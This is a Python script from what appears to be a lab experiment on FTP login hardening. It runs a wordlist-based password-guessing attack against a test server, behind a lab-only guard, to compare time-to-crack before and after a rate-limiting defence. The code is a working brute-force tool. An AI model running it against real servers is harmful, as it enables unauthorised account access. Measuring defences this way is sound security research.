"""E2: dictionary attack against USER/PASS, assuming no rate limiting
(spec section 6, experiment E2). Run against the baseline server to
establish a time-to-crack baseline; rerun against the v2 server
(--policy v2) to measure I2's effect.

Usage:
    python attacks/e2_bruteforce/bruteforce.py \\
        --host 172.28.0.10 --port 2121 \\
        --user alice --wordlist attacks/e2_bruteforce/wordlist.txt
"""
import argparse
import asyncio
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))
from attacks.lab_guard import assert_in_lab  # noqa: E402


async def try_login(host, port, user, password, timeout=5):
    reader, writer = await asyncio.open_connection(host, port)
    await reader.readline()  # 220
    writer.write(f"USER {user}\r\n".encode())
    await writer.drain()
    await reader.readline()  # 331
    writer.write(f"PASS {password}\r\n".encode())
    await writer.drain()
    reply = await asyncio.wait_for(reader.readline(), timeout=timeout)
    writer.close()
    return reply.decode(errors="replace").strip()


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=2121)
    ap.add_argument("--user", required=True)
    ap.add_argument("--wordlist", required=True)
    ap.add_argument("--out", default="/app/results/e2_bruteforce.jsonl")
    args = ap.parse_args()

    assert_in_lab(args.host)

    with open(args.wordlist) as f, open(args.out, "w") as out:
        for i, line in enumerate(f):
            password = line.strip()
            if not password:
                continue
            t0 = time.monotonic()
            try:
                reply = await try_login(args.host, args.port, args.user, password)
            except Exception as e:
                reply = f"ERROR {e}"
            elapsed = time.monotonic() - t0
            out.write(f'{{"attempt": {i}, "password": {password!r}, '
                      f'"reply": {reply!r}, "elapsed_s": {elapsed:.3f}}}\n')
            print(f"[{i}] {password!r} -> {reply} ({elapsed:.2f}s)")
            if reply.startswith("230"):
                print(f"SUCCESS after {i + 1} attempts: password={password!r}")
                return
    print("exhausted wordlist without success")


if __name__ == "__main__":
    asyncio.run(main())
